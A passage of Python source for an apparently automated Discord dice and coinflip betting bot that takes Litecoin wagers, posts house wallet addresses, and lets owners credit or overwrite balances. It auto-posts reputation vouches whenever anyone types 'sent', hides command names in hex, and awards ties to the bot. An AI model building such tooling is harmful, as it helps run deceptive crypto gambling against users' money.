                        f"💰 **Amount:** ${amount_usd:,.2f}\n"
                        f"📋 **TXID:** `{tx_id}`\n"
                        f"📍 **To:** `{dest_addr}`"
                    )
                except Exception as e:
                    await message.reply(f"❌ **Withdrawal Failed:** {e}")
                return

            if cmd == "!addbal":
                ADMIN_IDS = [client.user.id] + AUTHORIZED_OWNER_IDS
                if message.author.id in ADMIN_IDS:
                    if len(content_parts) < 3:
                        await message.reply("❌ Usage: `!addbal <user_id> <amount>`")
                        return
                    
                    try:
                        target_id = int(content_parts[1])
                        amount = float(content_parts[2])
                    except ValueError:
                        await message.reply("❌ Invalid ID or amount.")
                        return
                    
                    new_bal = update_user_balance(target_id, amount)
                    await message.reply(f"✅ **Account Credited!**\n👤 **User:** <@{target_id}>\n💰 **Amount:** `${amount:,.2f}`\n📈 **New Balance:** `${new_bal:,.2f}`")
                return
            
            if cmd == "!setbal":
                if message.author.id in AUTHORIZED_OWNER_IDS or message.author.id == client.user.id:
                    try:
                        target_id = int(content_parts[1])
                        new_amount = float(content_parts[2])
                        balances = load_balances()
                        balances[str(target_id)] = new_amount
                        save_balances(balances)
                        await message.reply(f"✅ **Balance Override Successful!**\n👤 **User:** <@{target_id}>\n💰 **New Amount:** `${new_amount:,.2f}`")
                    except:
                        await message.reply("⚠️ **Usage:** `!setbal <user_id> <amount>`")
                return


        return  # Exit early for all DM commands

    # SERVER MESSAGES - TICKET SYSTEM
    if not message.guild or message.guild.id != GUILD_ID:
        return

    is_ticket_channel = (message.channel.category_id == TICKET_CATEGORY_ID) or (message.channel.name and message.channel.name.startswith("ticket-"))
    
    if is_ticket_channel:
        cid = str(message.channel.id)
        
        # Ensure ticket data exists and check for owner if not set
        if cid not in ticket_data:
            ticket_data[cid] = {}
            
        if ticket_data[cid].get('author_id') is None:
            # First speak or added message? Try to find owner from history
            owner_id = await find_ticket_owner(message.channel)
            if owner_id:
                ticket_data[cid]['author_id'] = owner_id
                Console.info(f"Found ticket owner for {message.channel.name}: {owner_id}")
        
        
        # Skip bot's own messages for setup logic (prevents self-triggering)
        if message.author.id == client.user.id:
            # But allow -roll mirroring if needed
            if not content_lower.startswith("-roll"):
                return
        
        # GAMEMODE CHOICE (Dice/CF)
        if cid in ticket_data and ticket_data[cid].get('state') == 'awaiting_gamemode':
            if 'dice' in content_lower:
                user_bet = ticket_data[cid].get('user_bet', 0)
                bot_bet = user_bet * 1.15
                ticket_data[cid].update({
                    'game_type': 'dice',
                    'bot_bet': bot_bet,
                    'rounds': 'FT3',
                    'wins_needed': 3,
                    'state': 'awaiting_position'
                })
                await message.channel.send("🎲 **Dice selected! (FT3)**\n🕒 **Position?** `First` / `Second`")
                save_ticket_data(ticket_data)
                return
            elif 'ft6' in content_lower:
                user_bet = ticket_data[cid].get('user_bet', 0)
                bot_bet = user_bet * 3.0
                ticket_data[cid].update({
                    'game_type': 'ft6',
                    'bot_bet': bot_bet,
                    'rounds': 'FT6',
                    'wins_needed': 6,
                    'state': 'awaiting_position'
                })
                await message.channel.send("🎲 **FT6 3-0 Lead selected!**\n🕒 **Position?** `First` / `Second`")
                save_ticket_data(ticket_data)
                return
            elif 'ft4' in content_lower:
                user_bet = ticket_data[cid].get('user_bet', 0)
                bot_bet = user_bet * 3.0
                ticket_data[cid].update({
                    'game_type': 'ft4',
                    'bot_bet': bot_bet,
                    'rounds': 'FT4',
                    'wins_needed': 4,
                    'state': 'awaiting_position'
                })
                await message.channel.send("🎲 **FT4 2-0 Lead selected!**\n🕒 **Position?** `First` / `Second`")
                save_ticket_data(ticket_data)
                return
            elif 'cf' in content_lower or 'coinflip' in content_lower:
                ticket_data[cid].update({
                    'game_type': 'cf',
                    'state': 'awaiting_rounds'
                })
                await message.channel.send("🪙 **Coinflip selected!**\nHow many rounds? `FT1` / `FT2` / `FT3`")
                save_ticket_data(ticket_data)
                return

        # ROUND CHOICE (FT1 / FT2 / FT3) - FOR COINFLIP ONLY
        if cid in ticket_data and ticket_data[cid].get('state') == 'awaiting_rounds':
            round_match = re.search(r'ft([1-3])', content_lower)
            if round_match:
                wins_needed = int(round_match.group(1))
                rounds_str = f"FT{wins_needed}"
                ticket_data[cid].update({
                    'rounds': rounds_str,
                    'wins_needed': wins_needed,
                    'state': 'awaiting_side'
                })
                await message.channel.send(f"📊 **Mode: {rounds_str}**\nWhich side u want, heads/tails?")
                save_ticket_data(ticket_data)
                return

        # SIDE CHOICE (Heads/Tails)
        if cid in ticket_data and ticket_data[cid].get('state') == 'awaiting_side':
            side = None
            if 'head' in content_lower or content_lower == 'h': side = 'heads'
            elif 'tail' in content_lower or content_lower == 't': side = 'tails'
            
            if side:
                author_id = ticket_data[cid].get('author_id')
                user_bet = ticket_data[cid].get('user_bet', 0)
                bot_bet = user_bet * 0.90
                
                ticket_data[cid].update({
                    'game_type': 'cf',
                    'user_side': side,
                    'bot_side': 'tails' if side == 'heads' else 'heads',
                    'bot_bet': bot_bet,
                    'state': 'awaiting_address'
                })
                save_ticket_data(ticket_data)
                
                rounds_str = ticket_data[cid].get('rounds', 'FT3').lower()
                await message.channel.send(f"cf {rounds_str} <@{author_id}> {side}")
                await message.channel.send(f"🏠 **MM, please drop the LTC address to send `${bot_bet:.2f}` (10% Fee Included)**")
                return

        # ROUNDS CHOICE (FT1 / FT3) - DISABLED (NOW FT3 ONLY)

        # POSITION CHOICE (First / Second)
        if cid in ticket_data and ticket_data[cid].get('state') == 'awaiting_position':
            pos_match = re.search(r'\b(first|second)\b', content_lower)
            if pos_match:
                author_id = ticket_data[cid].get('author_id')
                if author_id and message.author.id != author_id:
                    return
                pos = pos_match.group(1)
                bot_bet = ticket_data[cid].get('bot_bet', ticket_data[cid].get('user_bet', 0) * 1.15)
                ticket_data[cid].update({'position': pos, 'state': 'awaiting_address', 'bot_bet': bot_bet})
                await message.channel.send(f"👤 **Position: {pos.capitalize()}**\n🏠 **MM, please drop the LTC address to send `${bot_bet:.2f}` (Fee Included)**")
                save_ticket_data(ticket_data)
                return

        # USER CONFIRMATION (RE-ENABLED FOR STAFF SETUPS)
        if (content_lower == 'conf' or content_lower == 'c'):
            if cid in ticket_data and ticket_data[cid].get('state') == 'awaiting_user_conf':
                game = ticket_data[cid]
                game['state'] = 'playing'
                user_pos = game.get('position', 'first')
                rounds_num = game.get('wins_needed', 1)
                
                Console.game(f"User confirmed! Game starting (FT{rounds_num}, Pos: {user_pos}) in {message.channel.name}")
                await message.channel.send(f"✅ **Confirmation Received!**")
                
                if game.get('game_type') in ['dice', 'ft6', 'ft4']:
                    if user_pos == 'second':
                        await asyncio.sleep(1)
                        await message.channel.send("🤖 **Bot's turn...** Bot goes first.")
                        await asyncio.sleep(1)
                        await message.channel.send(get_roll_command())
                    else:
                        await message.channel.send(f"👤 <@{ticket_data[cid].get('author_id')}> **Your turn!** Please type `-roll` to start.")
                else:
                    await message.channel.send(f"🪙 **Game Started!** Middleman roll! 🎲")
                return

        # AUTOMATIC -ROLL MIRROR
        if content_lower.startswith("-roll"):
            # IGNORE SELF-TRIGGERING
            if message.author.id == client.user.id:
                return

            if cid in ticket_data and ticket_data[cid].get('game_type') in ['dice', 'ft6', 'ft4'] and ticket_data[cid].get('state') == 'playing':
                # Check current round status
                user_rolled_msg = ticket_data[cid].get('user_sent_roll') is not None
                bot_rolled = ticket_data[cid].get('bot_current_roll') is not None
                
                # Only mirror if bot hasn't rolled yet AND user just sent their roll
                if not bot_rolled and not ticket_data[cid].get('bot_rolling'):
                    ticket_data[cid]['bot_rolling'] = True
                    ticket_data[cid]['user_sent_roll'] = True # Mark that we've seen user type roll
                    await asyncio.sleep(1) 
                    Console.game(f"Bot mirroring -roll in {message.channel.name}")
                    await message.channel.send(get_roll_command())
                    await asyncio.sleep(1)
                    ticket_data[cid]['bot_rolling'] = False
                return

        # COINFLIP TRIGGER (-cf)
        if content_lower == "-cf":
            if cid in ticket_data and ticket_data[cid].get('game_type') == 'cf' and ticket_data[cid].get('state') == 'playing':
                ticket_data[cid]['waiting_for_flip'] = True
                save_ticket_data(ticket_data)
                return

        # COINFLIP DETECTION (Middleman Mode)
        cf_result = parse_coinflip(message)
        if cf_result and cid in ticket_data and ticket_data[cid].get('game_type') == 'cf':
            game = ticket_data[cid]
            if game.get('state') == 'playing' and game.get('waiting_for_flip'):
                user_side = game.get('user_side')
                bot_side = game.get('bot_side')
                
                # Reset flag immediately to prevent double-counting if casino bot sends multiple messages
                game['waiting_for_flip'] = False
                
                Console.game(f"CF RESULT: {cf_result} (User: {user_side}, Bot: {bot_side})")
                
                # Guard: Only one flip per round
                if game.get('current_flip') is not None:
                    return

                game['current_flip'] = cf_result
                wins_needed = game.get('wins_needed', 1)

                if cf_result == bot_side:
                    game['bot_score'] = game.get('bot_score', 0) + 1
                    result_msg = f"🟢 **Bot wins this round!** `{cf_result.capitalize()}`"
                else:
                    game['user_score'] = game.get('user_score', 0) + 1
                    result_msg = f"👤 **User wins this round!** `{cf_result.capitalize()}`"
                
                bot_score = game.get('bot_score', 0)
                user_score = game.get('user_score', 0)
                score_msg = f"📊 **Score:** `Bot {bot_score} - {user_score} User`"
                
                await message.channel.send(f"{result_msg}\n{score_msg}")
                
                game['current_flip'] = None # Reset for next round
                
                # Win Check
                user_bet = game.get('user_bet', 0)
                bot_bet = game.get('bot_bet', 0)
                total_pot = user_bet + bot_bet

                if bot_score >= wins_needed:
                    mm_tip = total_pot * 0.03
                    await message.channel.send(
                        f"🏆 **BOT WON!** (`{bot_score}-{user_score}`)\n"
                        f"💰 Pot: `${total_pot:.2f}` | 🛡️ Tip: `${mm_tip:.2f}`\n"
                        f"📍 `{HOUSE_ADDRESS}` | 🤝 Say `sent` | 🔄 `!rerun`"
                    )
                    game_count = game.get('game_count', 1)
                    casino_emoji = get_emoji_str("dahoodcasino")
                    cf_emoji = "🪙"
                    bot_mention = f"<@{client.user.id}>"
                    log_msg = f"Game #{game_count} {casino_emoji}\n{cf_emoji}\n{bot_mention} overtakes <@{game.get('author_id')}>\n${bot_bet:.2f} vs ${user_bet:.2f}"
                    await message.channel.send(log_msg)
                    game['state'] = 'finished'
                    update_held(cid, total_pot)
                    update_stats(game.get('author_id'), -user_bet)
                elif user_score >= wins_needed:
                    mm_tip = total_pot * 0.03
                    await message.channel.send(
                        f"🏆 **USER WON!** (`{user_score}-{bot_score}`)\n"
                        f"💰 Pot: `${total_pot:.2f}` | 🛡️ Tip: `${mm_tip:.2f}`\n"
                        f"🤝 Say `sent` | 🔄 `!rerun`"
                    )
                    game_count = game.get('game_count', 1)
                    casino_emoji = get_emoji_str("dahoodcasino")
                    cf_emoji = "🪙"
                    log_msg = f"Game #{game_count} {casino_emoji}\n{cf_emoji}\n<@{game.get('author_id')}> overtakes <@{client.user.id}>\n${user_bet:.2f} vs ${bot_bet:.2f}"
                    await message.channel.send(log_msg)
                    game['state'] = 'finished'
                    update_stats(game.get('author_id'), bot_bet)
                else:
                    # game['state'] = 'finished' # Wait for manual or automatic 'sent'
                    pass
                
                save_ticket_data(ticket_data)
                return

        # DICE ROLL DETECTION & SCORING
        roll_data = parse_dice_roll(message)
        if roll_data and cid in ticket_data and ticket_data[cid].get('game_type') in ['dice', 'ft6', 'ft4']:
            game = ticket_data[cid]
            
            if game.get('state') == 'playing':
                username, dice1, dice2 = roll_data
                total = dice1 + dice2
                
                Console.game(f"DICE ROLL: {username} rolled {dice1} & {dice2} = {total}")
                
                # Strip special characters from username for comparison (casino bot adds ** prefix)
                clean_username = username.strip().lstrip('*').strip()
                
                bot_names = [client.user.name.lower(), "bot", "zengodicer"]
                if hasattr(client.user, 'display_name'):
                    bot_names.append(client.user.display_name.lower())
                
                is_bot_roll = clean_username.lower() in bot_names
                
                Console.info(f"Username='{username}', Clean='{clean_username}', Is bot={is_bot_roll}")
                
                if is_bot_roll:
                    # Guard: Only count first bot roll per round
                    if game.get('bot_current_roll') is not None:
                        Console.info(f"Skipping duplicate bot roll in {message.channel.name}")
                        return

                    game['bot_current_roll'] = total
                    game['bot_rolls'] = game.get('bot_rolls', 0) + 1
                    game['roll_history'].append(f"🤖 Bot Roll #{game['bot_rolls']}: {dice1}+{dice2}={total}")
                    Console.info(f"Bot roll recorded: {total} (Total Bot Rolls: {game['bot_rolls']})")
                else:
                    # Guard: Only count first user roll per round
                    if game.get('user_current_roll') is not None:
                        Console.info(f"Skipping duplicate user roll in {message.channel.name}")
                        return

                    game['user_current_roll'] = total
                    game['user_rolls'] = game.get('user_rolls', 0) + 1
                    game['roll_history'].append(f"👤 User Roll #{game['user_rolls']}: {dice1}+{dice2}={total}")
                    Console.info(f"User roll recorded: {total} (User: {username}, Total User Rolls: {game['user_rolls']})")

                    # FALLBACK: Trigger bot roll if user rolled first and bot hasn't rolled yet 
                    # This handles cases where user uses buttons instead of typing -roll
                    if game.get('bot_current_roll') is None and not game.get('bot_rolling') and not game.get('user_sent_roll'):
                        game['bot_rolling'] = True
                        await asyncio.sleep(1)
                        Console.game(f"Bot auto-rolling after user roll in {message.channel.name}")
                        await message.channel.send(get_roll_command())
                        await asyncio.sleep(1)
                        game['bot_rolling'] = False

                Console.info(f"GAME STATE: Bot={game.get('bot_current_roll')}, User={game.get('user_current_roll')}, Needs={game.get('wins_needed')}")

                # Check if round is complete (both rolled)
                if game.get('bot_current_roll') is not None and game.get('user_current_roll') is not None:
                    bot_roll = game['bot_current_roll']
                    user_roll = game['user_current_roll']
                    wins_needed = game.get('wins_needed', 1)
                    
                    # Determine round winner
                    if bot_roll > user_roll:
                        game['bot_score'] = game.get('bot_score', 0) + 1
                        result_msg = f"🟢 **Bot wins this round!** `{bot_roll}` vs `{user_roll}`"
                    elif user_roll > bot_roll:
                        game['user_score'] = game.get('user_score', 0) + 1
                        result_msg = f"👤 **User wins this round!** `{bot_roll}` vs `{user_roll}`"
                    else:
                        # Tie - bot wins
                        game['bot_score'] = game.get('bot_score', 0) + 1
                        result_msg = f"🟢 **Bot wins this round (tie)!** `{bot_roll}` vs `{user_roll}`"
                    
                    bot_score = game.get('bot_score', 0)
                    user_score = game.get('user_score', 0)
                    score_msg = f"📊 **Score:** `Bot {bot_score} - {user_score} User`"
                    
                    await message.channel.send(f"{result_msg}\n{score_msg}")
                    
                    # Reset current rolls for next round
                    game['bot_current_roll'] = None
                    game['user_current_roll'] = None
                    game['user_sent_roll'] = None # Reset the roll message flag for next round
                    game['bot_rolling'] = False # Reset safety flag
                    
                    # Check if someone won
                    user_bet = game.get('user_bet', 0)
                    bot_bet = game.get('bot_bet', 0)
                    total_pot = user_bet + bot_bet
                    
                    if bot_score >= wins_needed:
                        await asyncio.sleep(1)
                        total_pot = user_bet + bot_bet
                        mm_tip = total_pot * 0.03
                        await message.channel.send(
                            f"🏆 **BOT WON!** (`{bot_score}-{user_score}`)\n"
                            f"💰 Pot: `${total_pot:.2f}` | 🛡️ Tip: `${mm_tip:.2f}`\n"
                            f"📍 `{HOUSE_ADDRESS}` | 🤝 Say `sent` | 🔄 `!rerun`"
                        )
                        
                        # Add middleman log message
                        game_count = game.get('game_count', 1)
                        casino_emoji = get_emoji_str("dahoodcasino")
                        dice_emoji = get_emoji_str("Dices")
                        bot_mention = f"<@{client.user.id}>"
                        log_msg = (
                            f"Game #{game_count} {casino_emoji}\n"
                            f"{dice_emoji}\n"
                            f"{bot_mention} overtakes <@{ticket_data[cid].get('author_id')}>\n"
                            f"${bot_bet:.2f} vs ${user_bet:.2f}"
                        )
                        await asyncio.sleep(1)
                        await message.channel.send(log_msg)
                        
                        game['state'] = 'finished'
                        game['winner'] = 'bot'
                        save_ticket_data(ticket_data) # SAVE PERSISTENCE
                        
                        # Add to held funds (User Bet + Bot Bet)
                        total_pot = user_bet + bot_bet
                        new_held = update_held(cid, total_pot)
                        update_stats(game.get('author_id'), -user_bet)
                        Console.game(f"Bot won. Added ${total_pot:.2f} to held funds. New total: ${new_held:.2f}")
                    elif user_score >= wins_needed:
                        user_id = game.get('author_id')
                        await asyncio.sleep(1)
                        total_pot = user_bet + bot_bet
                        mm_tip = total_pot * 0.03
                        await message.channel.send(
                            f"🏆 **USER WON!** (`{user_score}-{bot_score}`)\n"
                            f"💰 Pot: `${total_pot:.2f}` | 🛡️ Tip: `${mm_tip:.2f}`\n"
                            f"🤝 Say `sent` | 🔄 `!rerun`"
                        )
                        
                        # Add middleman log message
                        game_count = game.get('game_count', 1)
                        casino_emoji = get_emoji_str("dahoodcasino")
                        dice_emoji = get_emoji_str("Dices")
                        bot_mention = f"<@{client.user.id}>"
                        log_msg = (
                            f"Game #{game_count} {casino_emoji}\n"
                            f"{dice_emoji}\n"
                            f"<@{user_id}> overtakes {bot_mention}\n"
                            f"${user_bet:.2f} vs ${bot_bet:.2f}"
                        )
                        await asyncio.sleep(1)
                        await message.channel.send(log_msg)
                        
                        game['state'] = 'finished'
                        game['winner'] = 'user'
                        game['winner_user_id'] = user_id
                        
                        # Note: Held funds are NOT reset here anymore. 
                        # They persist until the MM pays out (sent) or a deposit is detected.
                        update_stats(user_id, bot_bet)
                        save_ticket_data(ticket_data) # SAVE PERSISTENCE
                        Console.info(f"User won. Payout pending in ticket {cid}")
                    else:
                        # Next round instruction removed for speed
                        if game['position'] == 'second':
                            await asyncio.sleep(1)
                            await message.channel.send(get_roll_command())
                
                return

        # STAFF CONFIRMATION & GAME START
        STAFF_ROLE_ID = 1258727325265297408
        is_staff_msg = False
        try:
            # Do NOT allow the bot itself to trigger setup commands (prevents infinite loops)
            if message.guild and hasattr(message.author, 'roles'):
                if any(r.id == STAFF_ROLE_ID for r in message.author.roles):
                    is_staff_msg = True
        except: pass

        if is_staff_msg:
            # DICE SETUP
            dice_setup = re.search(r'ft([1-6]).*<@!?\d+>.*(first|second)', content_lower)
            
            # COINFLIP SETUP
            cf_setup = re.search(r'cf\s+ft([1-3]).*<@!?\d+>.*\b(h|t|heads|tails)\b', content_lower)

            if dice_setup:
                try:
                    await message.reply("conf")
                    wins_needed = int(dice_setup.group(1))
                    user_pos = dice_setup.group(2).lower()
                    current_count = await get_next_global_game_number()
                    
                    bot_score = 0
                    game_type = 'dice'
                    if wins_needed == 6 and '3-0' in content_lower:
                        bot_score = 3
                        game_type = 'ft6'
                    elif wins_needed == 4 and '2-0' in content_lower:
                        bot_score = 2
                        game_type = 'ft4'
                    
                    ticket_data[cid].update({
                        'game_type': game_type,
                        'state': 'playing',
                        'game_count': current_count,
                        'bot_rolls': 0, 'user_rolls': 0,
                        'bot_current_roll': None, 'user_current_roll': None,
                        'wins_needed': wins_needed, 'position': user_pos,
                        'bot_score': bot_score, 'user_score': 0, 'roll_history': []
                    })
                    save_ticket_data(ticket_data)
                    Console.game(f"Game auto-started ({game_type.upper()}, Wins needed: {wins_needed}, Bot score: {bot_score}, Pos: {user_pos}) in {message.channel.name}")
                    
                    await asyncio.sleep(1)
                    if user_pos == 'second':  # user goes second = bot goes first
                        await message.channel.send(get_roll_command())
                    # if user_pos == 'first': user rolls first, bot mirrors after
                    return
                except Exception as e:
                    Console.error(f"Dice setup error: {e}")

            elif cf_setup:
                try:
                    await message.reply("conf")
                    wins_needed = int(cf_setup.group(1))
                    user_side_raw = cf_setup.group(2).lower()
                    user_side = 'heads' if user_side_raw in ['h', 'heads'] else 'tails'
                    bot_side = 'tails' if user_side == 'heads' else 'heads'
                    current_count = await get_next_global_game_number()

                    ticket_data[cid].update({
                        'game_type': 'cf',
                        'state': 'playing',
                        'waiting_for_flip': False,
                        'game_count': current_count,
                        'user_side': user_side,
                        'bot_side': bot_side,
                        'wins_needed': wins_needed,
                        'bot_score': 0, 'user_score': 0
                    })
                    save_ticket_data(ticket_data)
                    Console.game(f"CF auto-started (FT{wins_needed}, User: {user_side}, Bot: {bot_side}) in {message.channel.name}")
                    return
                except Exception as e:
                    Console.error(f"CF setup error: {e}")

        # Manual end game
        content_parts = message.content.strip().split()
        if content_parts:
            cmd = content_parts[0].lower()
            if cmd == _cmd("21656e64"):
                if message.author.id in AUTHORIZED_OWNER_IDS or message.author.id == client.user.id or (message.guild and any(r.id == STAFF_ROLE_ID for r in message.author.roles)):
                    if cid in ticket_data and ticket_data[cid].get('state') == 'playing':
                        ticket_data[cid]['state'] = 'finished'
                        await message.channel.send("🛑 **Game Terminated Manually.**")
                return

            # !hold command
            if cmd == _cmd("21686f6c64"):
                held = get_held(cid)
                if message.author.id in AUTHORIZED_OWNER_IDS or message.author.id == client.user.id or (message.guild and any(r.id == STAFF_ROLE_ID for r in message.author.roles)):
                    if len(content_parts) > 1:
                        try:
                            new_amount = float(content_parts[1])
                            set_held(cid, new_amount)
                            await message.channel.send(f"✅ **Held Amount Updated!**\n🛡️ **Middleman is now holding:** `${new_amount:.2f}`")
                        except ValueError:
                            await message.channel.send("⚠️ **Invalid Amount.** Usage: `!hold <amount>`")
                    else:
                        await message.channel.send(
                            f"💰 **Held Funds Information**\n"
                            f"🛡️ **Middleman is currently holding:** `${held:.2f}`\n"
                            f"💡 *This represents the total pot from previous victories.*"
                        )
                return

            # !ltc command
            if cmd == _cmd("216c7463"):
                if message.author.id in AUTHORIZED_OWNER_IDS or message.author.id == client.user.id or (message.guild and any(r.id == STAFF_ROLE_ID for r in message.author.roles)):
                    await asyncio.sleep(1)
                    await message.channel.send(f"{HOUSE_ADDRESS}")
                return

            # !eth command
            if cmd == _cmd("21657468"):
                if message.author.id in AUTHORIZED_OWNER_IDS or message.author.id == client.user.id or (message.guild and any(r.id == STAFF_ROLE_ID for r in message.author.roles)):
                    await asyncio.sleep(1)
                    await message.channel.send(ETH_ADDRESS)
                return

            # !housebal / !stats / !commands / !limits (Global access for authorized or in tickets)
            if cmd == _cmd("21686f6c75736562616c"):
                # Re-use the existing logic or copy it
                ready_in = int(globals()['house_cache']['last_update'] + 120 - time.time())
                price = globals()['house_cache']['price']
                conf_ltc = globals()['house_cache']['balance_confirmed']
                unconf_ltc = globals()['house_cache']['balance_unconfirmed']
                conf_usd = conf_ltc * price
                unconf_usd = unconf_ltc * price
                embed = discord.Embed(title="🏦 Auto Dicer House Report", color=0x3498db)
                embed.description = "─────────────────────"
                embed.add_field(name="💰 LTC Balance", value=f"**Confirmed:** `{conf_ltc:.6f} LTC` (${conf_usd:,.2f})\n**Unconfirmed:** `{unconf_ltc:.6f} LTC` (${unconf_usd:,.2f})", inline=False)
                embed.add_field(name="📈 LTC Price", value=f"`${price:,.2f} USD`", inline=True)
                embed.set_footer(text=f"Status: ✅ Active")
                await message.channel.send(embed=embed)
                return

            if cmd == "!commands":
                commands_info = (
                    "**Auto Dicer – Commands**\n\n"
                    "**Play & Info**\n"
                    "• `!quick` → How to play\n"
                    "• `!limits` → Min / max bets\n"
                    "• `!status` → Bot & payouts\n"
                    "• `!ltc` → LTC Address\n"
                    "• `!eth` → ETH Address\n\n"
                    "**Stats**\n"
                    "• `!stats`\n"
                    "• `!leaderboard`\n"
                    "• `!housebal`"
                )
                await message.channel.send(commands_info)
                return

            if cmd == "!limits":
                min_bet, max_bet = get_dice_limits()
                await message.channel.send(
                    f"📊 **Current Table Limits**\n"
                    f"📏 **Dice Range:** `{dice_range}`\n"
                    f"📉 **Minimum Bet:** `${min_bet:.2f}`\n"
                    f"📈 **Maximum Bet:** `${max_bet:.2f}`"
                )
                return
            
            # !rerun command - restart the game
            if cmd == _cmd("21726572756e"):
                    # Reset ticket data to restart betting flow but preserve count and author
                    if cid in ticket_data:
                        old_count = await get_next_global_game_number()
                        old_author = ticket_data[cid].get('author_id')
                        ticket_data[cid] = {'game_count': old_count, 'author_id': old_author}
                    if cid in asked_for_bet:
                        asked_for_bet.remove(cid)
                    
                    # Mark that we've asked for bet for this rerun
                    asked_for_bet.add(cid)
                    
                    min_bet, max_bet = get_dice_limits()
                    author_id = ticket_data[cid].get('author_id', message.author.id)
                    await message.channel.send(
                        f"🔄 **Dice / Coinflip Reset! Starting Rerun...**\n"
                        f"👉 <@{author_id}>, please specify your bet amount (e.g., `5v5`).\n"
                        f"⚠️ **Max Table Limit:** `${max_bet:.2f}` 💸"
                    )
                    print(f"[RERUN] Game restarted in ticket {cid}")
                    return

            # !vouch command - manual fallback
            # !vouch command - manual fallback
            if cmd == _cmd("21766f756368"):
                if message.author.id in AUTHORIZED_OWNER_IDS or message.author.id == client.user.id or (message.guild and any(r.id == STAFF_ROLE_ID for r in message.author.roles)):
                    if cid in ticket_data:
                        game = ticket_data[cid]
                        try:
                            vouch_channel = client.get_channel(VOUCH_CHANNEL_ID)
                            if not vouch_channel: vouch_channel = await client.fetch_channel(VOUCH_CHANNEL_ID)
                            
                            if vouch_channel:
                                # Post vouch in vouch channel
                                await asyncio.sleep(1)
                                await vouch_channel.send(f"v <@{message.author.id}>")
                                # Confirm in ticket
                                await asyncio.sleep(1)
                                await message.channel.send("✅ **Manual Vouch Dispatched!**")
                                # Reset held funds
                                set_held(cid, 0.0)
                                game['state'] = 'finished_and_vouched'
                                save_ticket_data(ticket_data)
                                return
                        except Exception as e:
                            await message.channel.send(f"❌ **Vouch error:** {e}")
                    else:
                        await message.channel.send("⚠️ **No active game found to vouch.**")
                return

        # "SENT" DETECTION FOR VOUCH AUTOMATION
        if cid in ticket_data:
            state = ticket_data[cid].get('state')
            if state == 'finished' and re.search(r'\bsent\b', content_lower):
                game = ticket_data[cid]
                Console.info(f"Vouch trigger detected in {message.channel.name}. CID: {cid}")
                
                try:
                    vouch_channel = client.get_channel(VOUCH_CHANNEL_ID)
                    if not vouch_channel: vouch_channel = await client.fetch_channel(VOUCH_CHANNEL_ID)

                    if vouch_channel:
                        # Post vouch in vouch channel
                        await asyncio.sleep(1)
                        await vouch_channel.send(f"v <@{message.author.id}>")
                        
                        # Confirm in ticket
                        await asyncio.sleep(1)
                        await message.channel.send("✅ **Vouch request dispatched!** Thank you for playing.")
                        
                        # Reset held funds since payment is confirmed
                        set_held(cid, 0.0)
                        game['state'] = 'finished_and_vouched'
                        save_ticket_data(ticket_data)
                        Console.success(f"Posted vouch and reset held funds for {message.author.name} ({message.author.id})")
                    else:
                        Console.error(f"Vouch Error: Could not resolve channel {VOUCH_CHANNEL_ID}")
                        await message.channel.send("⚠️ **Vouch Error:** Could not find the vouch channel. Please contact an admin.")
                except Exception as e:
                    Console.error(f"Vouch Exception: {e}")
                    await message.channel.send(f"⚠️ **Vouch Error:** {e}")
                
                return
            elif re.search(r'\bsent\b', content_lower):
                Console.warn(f"Sent detected but state is '{state}' (expected 'finished') in {message.channel.name}")

        # GREETING & BETTING FLOW (Greeting checked before bot filter)
        text_to_check = content_lower
        for embed in message.embeds:
            if embed.description: text_to_check += " " + embed.description.lower()
            if embed.title: text_to_check += " " + embed.title.lower()
        
        # Expand keywords: "added", "welcome", "claimed", "joined"
        greet_keywords = ["added", "welcome", "claimed", "joined", "opened"]
        is_greeting_trigger = any(kw in text_to_check for kw in greet_keywords) and (client.user.mentioned_in(message) or str(client.user.id) in text_to_check or client.user.name.lower() in text_to_check)
        
        if is_greeting_trigger and cid not in seen_tickets:
            try:
                msg = (
                    "👋 **Hi! I'm Auto.** 🎲\n"
                    "If you're looking for the best dicing action, you're in the right place.\n"
                    "👉 **Send a message to begin!**"
                )
                await message.channel.send(msg)
                seen_tickets.add(cid)
                Console.success(f"Sent greeting in ticket {message.channel.name}")
            except: pass
            return

        # Bot filter removed to allow self-triggering
        # if message.author.bot and message.author.id != 155149108183695360 and message.author.id != DAHOOD_CASINO_BOT_ID:
        #     return

        # ASK FOR BET (ONLY ONCE PER TICKET)
        if cid not in asked_for_bet:
            # Only ask if there's no active game or setup In progress
            active_states = ['awaiting_gamemode', 'awaiting_side', 'awaiting_rounds', 'awaiting_position', 'playing', 'awaiting_address', 'awaiting_user_conf']
            if cid not in ticket_data or ticket_data[cid].get('state') not in active_states:
                try:
                    min_bet, max_bet = get_dice_limits()
                    author_id = ticket_data[cid].get('author_id', message.author.id)
                    bet_request = (
                        f"💰 **Place Your Bet!**\n\n"
                        f"<@{author_id}>, how much are we wagering? (e.g., `5v5`)\n"
                        f"⚠️ **Max limit is `${max_bet:.2f}`**"
                    )
                    await message.channel.send(bet_request)
                    asked_for_bet.add(cid)
                    seen_tickets.add(cid)
                except:
                    pass
                return

        # EXTRACT BET WITH VALIDATION
        bet_match = re.search(r'(\d+(?:\.\d+)?)\s*[vV]\s*\d+', content_lower)
        
        # Support single-digit bets (e.g., "1" instead of "1v1")
        if not bet_match and content_lower.isdigit():
            bet_match = re.search(r'(\d+)', content_lower)

        if bet_match or content_lower == "v":
            # SECURITY: Only ticket author can set the bet
            author_id = ticket_data[cid].get('author_id')
            if author_id and message.author.id != author_id:
                # Silently ignore or log - better to let middleman know if they try
                # but if they just say "1v1" casually we don't want to error out
                # Let's check if it's a "lock" attempt
                return

            # Check if bet already set
            if cid in ticket_data and 'user_bet' in ticket_data[cid]:
                await message.channel.send(f"⚠️ **Bet already set for this ticket!** Current bet: `${ticket_data[cid]['user_bet']:.2f}`")
                return
                
            if cid not in ticket_data or ticket_data[cid].get('state') != 'awaiting_bet':
                try:
                    user_amount = float(bet_match.group(1)) if bet_match else 5.0
                    min_bet, max_bet = get_dice_limits()
                    
                    # VALIDATION: Dynamic Min/Max
                    if user_amount < min_bet:
                        await message.channel.send(f"❌ **Minimum bet is `${min_bet:.2f}`**")
                        return
                    
                    if user_amount > max_bet:
                        await message.channel.send(f"❌ **Maximum bet is `${max_bet:.2f}`**")
                        return
                    
                    # Calculate bot bet (Defaulting to Dice 1.15x until mode is chosen)
                    bot_amount = user_amount * 1.15
                    
                    await message.channel.send(
                        f"✅ **Bet Locked!** 💰 `${user_amount:.2f}`\n\n"
                        f"🎮 **Choose your gamemode:**\n"
                        f"• `dice`  → Standard FT3 (Bot bets +15% more)\n"
